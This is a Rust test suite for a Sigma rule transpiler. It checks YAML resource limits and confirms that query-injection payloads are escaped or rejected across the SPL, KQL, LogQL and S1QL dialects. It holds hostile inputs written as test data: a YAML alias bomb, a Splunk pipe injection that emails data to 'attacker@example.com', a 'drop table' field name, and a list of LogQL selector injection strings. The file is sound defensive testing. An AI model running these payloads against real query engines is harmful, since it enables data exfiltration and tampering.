use soclens_sigma::{
    parse_sigma_rule, transpile_yaml, transpile_yaml_all, Dialect, SigmaError, TranspileOptions,
    MAX_SIGMA_YAML_BYTES,
};

#[test]
fn rejects_yaml_alias_bomb() {
    let bomb = r#"
title: Alias Bomb
detection:
  a: &a ["lol", "lol", "lol"]
  b: &b [*a, *a, *a]
  condition: a
"#;
    let err = parse_sigma_rule(bomb).unwrap_err();
    assert!(matches!(err, SigmaError::LimitExceeded { ref limit, .. } if limit == "yaml_aliases"));
}

#[test]
fn rejects_deeply_nested_yaml() {
    let mut yaml = String::from(
        "title: Deep
detection:
  s:
    ",
    );
    yaml.push_str(&"[".repeat(80));
    yaml.push('1');
    yaml.push_str(&"]".repeat(80));
    yaml.push_str(
        "
  condition: s
",
    );
    let err = parse_sigma_rule(&yaml).unwrap_err();
    assert!(
        matches!(err, SigmaError::LimitExceeded { ref limit, .. } if limit == "max_yaml_depth")
    );
}

#[test]
fn rejects_oversized_yaml() {
    let big = format!(
        "title: Big
detection:
  s:
    a: '{}'
  condition: s
",
        "x".repeat(MAX_SIGMA_YAML_BYTES + 128)
    );
    let err = parse_sigma_rule(&big).unwrap_err();
    assert!(
        matches!(err, SigmaError::LimitExceeded { ref limit, .. } if limit == "max_yaml_bytes")
    );
}

#[test]
fn rejects_excessive_yaml_nodes() {
    let mut yaml = String::from(
        "title: ManyNodes
detection:
  s:
    f:
",
    );
    for i in 0..10_100 {
        yaml.push_str(&format!(
            "      - v{i}
"
        ));
    }
    yaml.push_str(
        "  condition: s
",
    );
    let err = parse_sigma_rule(&yaml).unwrap_err();
    assert!(
        matches!(err, SigmaError::LimitExceeded { ref limit, .. } if limit == "max_yaml_nodes")
    );
}

#[test]
fn rejects_deeply_nested_condition() {
    let cond = format!("{}s{}", "(".repeat(70), ")".repeat(70));
    let yaml = format!(
        "title: DeepCond
detection:
  s:
    a: b
  condition: '{cond}'
"
    );
    let err = parse_sigma_rule(&yaml).unwrap_err();
    assert!(
        matches!(err, SigmaError::LimitExceeded { ref limit, .. } if limit == "max_condition_depth")
    );
}

#[test]
fn escapes_injection_payloads_across_all_dialects() {
    let payload_rule = r#"
title: Injection Escaping Test
logsource:
  product: windows
  service: security
detection:
  sel:
    CommandLine|contains:
      - 'foo" | outputlookup evil.csv | sendemail to=attacker@example.com'
      - '`evil_macro`'
      - "line1\nline2"
  condition: sel
"#;
    let opts = TranspileOptions::default();
    let outputs = transpile_yaml_all(payload_rule, &Dialect::all(), &opts).unwrap();

    let spl = &outputs[0].query;
    // Unescaped quote cannot close the literal and inject `| outputlookup`
    assert!(spl.contains(r#"\" | outputlookup"#));
    // Backtick macro invocation must be stripped in SPL
    assert!(!spl.contains('`'));
    assert!(!spl.contains('\n'));

    let kql = &outputs[1].query;
    assert!(kql.contains(r#"\" | outputlookup"#));
    assert_eq!(kql.lines().count(), 2);

    let logql = &outputs[2].query;
    assert!(logql.contains(r#"\" \\| outputlookup"#));
    assert!(!logql.contains('\n'));

    let s1ql = &outputs[3].query;
    assert!(s1ql.contains(r#"\" | outputlookup"#));
    assert!(!s1ql.contains('\n'));
}

#[test]
fn rejects_invalid_field_identifiers_and_cidrs_and_selectors() {
    let bad_field_rule = r#"
title: Bad Field
detection:
  s:
    'Image | outputlookup': 'cmd.exe'
  condition: s
"#;
    let out = transpile_yaml(bad_field_rule, Dialect::Spl, &TranspileOptions::default())
        .expect("pipe-separated unknown modifier should warn without injecting");
    assert!(
        !out.warnings.is_empty(),
        "expected warning for unknown modifier 'outputlookup'"
    );
    assert!(
        !out.query.contains("outputlookup"),
        "unknown modifier leaked into SPL: {}",
        out.query
    );

    let bad_field_semi = r#"
title: Bad Field Semicolon
detection:
  s:
    'Image;drop table': 'cmd.exe'
  condition: s
"#;
    let err = parse_sigma_rule(bad_field_semi).unwrap_err();
    assert!(matches!(err, SigmaError::InvalidFieldIdentifier { .. }));

    let bad_cidr = r#"
title: Bad CIDR
detection:
  s:
    src_ip|cidr: '10.0.0.0/99'
  condition: s
"#;
    let err = transpile_yaml(bad_cidr, Dialect::Spl, &TranspileOptions::default()).unwrap_err();
    assert!(matches!(err, SigmaError::InvalidValue { .. }));

    let valid_rule = r#"
title: Ok
detection:
  s:
    host: 'web01'
  condition: s
"#;
    let bad_opts = TranspileOptions {
        logql_stream_selector: Some("{job=\"a\"} | drop".into()),
        ..TranspileOptions::default()
    };
    let err = transpile_yaml(valid_rule, Dialect::Logql, &bad_opts).unwrap_err();
    assert!(matches!(err, SigmaError::InvalidValue { .. }));
}

#[test]
fn structured_diagnostics_for_malformed_yaml_and_rules() {
    let bad_yaml = "title: [unclosed
";
    let err = parse_sigma_rule(bad_yaml).unwrap_err();
    assert!(matches!(err, SigmaError::YamlParse { line: Some(_), .. }));

    let missing_title = "detection:
  s:
    a: b
  condition: s
";
    let err = parse_sigma_rule(missing_title).unwrap_err();
    assert!(matches!(err, SigmaError::InvalidRule { field: Some(ref f), .. } if f == "title"));

    let missing_cond = "title: No Cond
detection:
  s:
    a: b
";
    let err = parse_sigma_rule(missing_cond).unwrap_err();
    assert!(
        matches!(err, SigmaError::InvalidRule { field: Some(ref f), .. } if f == "detection.condition")
    );

    let bad_cond = "title: Bad Cond
detection:
  s:
    a: b
  condition: '(s and'
";
    let err = parse_sigma_rule(bad_cond).unwrap_err();
    assert!(matches!(err, SigmaError::InvalidCondition { .. }));
}

#[test]
fn rejects_logql_stream_selector_injection_vectors() {
    let valid_rule = r#"
title: Selector Injection Guard
detection:
  s:
    host: 'web01'
  condition: s
"#;

    let injection_vectors = [
        r#"{a="b"} or {job=~".+"}"#,
        r#"{a="b"} and {c="d"}"#,
        r#"{a="b"} unless {c="d"}"#,
        r#"{a="b"} + {c="d"}"#,
        r#"{a="b"} or vector(1)"#,
        r#"{a="b\\"} or {job=~".+"}"#,
        r#"{a=`b\`} or {job=~`.*`}"#,
        r#"{a="b"} | drop"#,
        r#"{a="b"} |= "secret""#,
        r#"{a="b"} # comment"#,
        r#"{a="b" # comment }"#,
        r#"count_over_time({a="b"}[5m])"#,
        r#"({a="b"})"#,
        r#"{a="b"}[5m]"#,
        "{}",
        r#"{{a="b"}}"#,
        r#"{a="b"}}"#,
        r#"{a="b" c="d"}"#,
        r#"{1bad="v"}"#,
        r#"{a=="b"}"#,
        r#"{a='b'}"#,
        "{a=\"b\"}\n| drop",
        "{a=\"b\u{202E}\"}",
        "\u{200B}{a=\"b\"}",
        "\u{00A0}",
        "\n",
        "\0",
        "\u{202E}",
        r#"{a="\U00110000"}"#,
        r#"{a="\U000E0001"}"#,
        r#"{a="\u0007"}"#,
        r#"{a="\007"}"#,
        r#"{a="\0"}"#,
        r#"{a="\089"}"#,
        "{a=\"b\\",
    ];

    for selector in injection_vectors {
        let opts = TranspileOptions {
            logql_stream_selector: Some(selector.into()),
            ..TranspileOptions::default()
        };
        let err = transpile_yaml(valid_rule, Dialect::Logql, &opts).unwrap_err();
        assert!(
            matches!(err, SigmaError::InvalidValue { ref field, .. } if field == "logql_stream_selector"),
            "selector injection vector must be rejected: {selector:?}"
        );
    }

    let bidi_logsource_rule = "title: BiDi Logsource\nlogsource:\n  product: \"win\u{202E}dows\"\ndetection:\n  s:\n    host: 'web01'\n  condition: s\n";
    assert!(matches!(
        transpile_yaml(
            bidi_logsource_rule,
            Dialect::Logql,
            &TranspileOptions::default()
        )
        .unwrap_err(),
        SigmaError::InvalidValue { .. }
    ));
}

#[test]
fn accepts_valid_custom_logql_stream_selectors() {
    let valid_rule = r#"
title: Valid Selector Test
detection:
  s:
    host: 'web01'
  condition: s
"#;

    let opts = TranspileOptions {
        logql_stream_selector: Some(r#" { job = "syslog" , env != "dev" } "#.into()),
        ..TranspileOptions::default()
    };
    let out = transpile_yaml(valid_rule, Dialect::Logql, &opts).unwrap();
    assert!(out
        .query
        .starts_with(r#"{job="syslog", env!="dev"} | json | "#));

    let pipe_in_regex_opts = TranspileOptions {
        logql_stream_selector: Some(r#"{job=~"web|api"}"#.into()),
        ..TranspileOptions::default()
    };
    let out_re = transpile_yaml(valid_rule, Dialect::Logql, &pipe_in_regex_opts).unwrap();
    assert!(out_re.query.starts_with(r#"{job=~"web|api"} | json | "#));

    let backtick_opts = TranspileOptions {
        logql_stream_selector: Some(r#"{path=~`C:\Windows\.*`}"#.into()),
        ..TranspileOptions::default()
    };
    let out_bt = transpile_yaml(valid_rule, Dialect::Logql, &backtick_opts).unwrap();
    assert!(out_bt
        .query
        .starts_with(r#"{path=~"C:\\Windows\\.*"} | json | "#));

    let escaped_opts = TranspileOptions {
        logql_stream_selector: Some(r#"{a="b\"} or {job=~\".+"}"#.into()),
        ..TranspileOptions::default()
    };
    let out_esc = transpile_yaml(valid_rule, Dialect::Logql, &escaped_opts).unwrap();
    assert!(out_esc
        .query
        .starts_with(r#"{a="b\"} or {job=~\".+"} | json | "#));

    let blank_opts = TranspileOptions {
        logql_stream_selector: Some("  \t  ".into()),
        ..TranspileOptions::default()
    };
    let out_blank = transpile_yaml(valid_rule, Dialect::Logql, &blank_opts).unwrap();
    assert!(out_blank.query.starts_with(r#"{job=~".+"} | json | "#));

    let empty_opts = TranspileOptions {
        logql_stream_selector: Some(String::new()),
        ..TranspileOptions::default()
    };
    let out_empty = transpile_yaml(valid_rule, Dialect::Logql, &empty_opts).unwrap();
    assert!(out_empty.query.starts_with(r#"{job=~".+"} | json | "#));

    // Exact positive boundary limits: max label length, max matcher count, and max byte length.
    let max_label_sel = format!(
        "{{ {}=\"v\" }}",
        "a".repeat(soclens_sigma::MAX_LOGQL_LABEL_LEN)
    );
    assert!(soclens_sigma::validate_logql_stream_selector(&max_label_sel).is_ok());

    let max_matchers_sel = format!(
        "{{{}}}",
        (0..soclens_sigma::MAX_LOGQL_SELECTOR_MATCHERS)
            .map(|i| format!("l{i}=\"v\""))
            .collect::<Vec<_>>()
            .join(",")
    );
    assert!(soclens_sigma::validate_logql_stream_selector(&max_matchers_sel).is_ok());

    let max_bytes_sel = format!(
        "{{a=\"{}\"}}",
        "x".repeat(soclens_sigma::MAX_LOGQL_SELECTOR_BYTES - 6)
    );
    assert_eq!(max_bytes_sel.len(), soclens_sigma::MAX_LOGQL_SELECTOR_BYTES);
    assert!(soclens_sigma::validate_logql_stream_selector(&max_bytes_sel).is_ok());

    let over_max_bytes_sel = format!(
        "{{a=\"{}\"}}",
        "x".repeat(soclens_sigma::MAX_LOGQL_SELECTOR_BYTES - 5)
    );
    assert!(soclens_sigma::validate_logql_stream_selector(&over_max_bytes_sel).is_err());
}
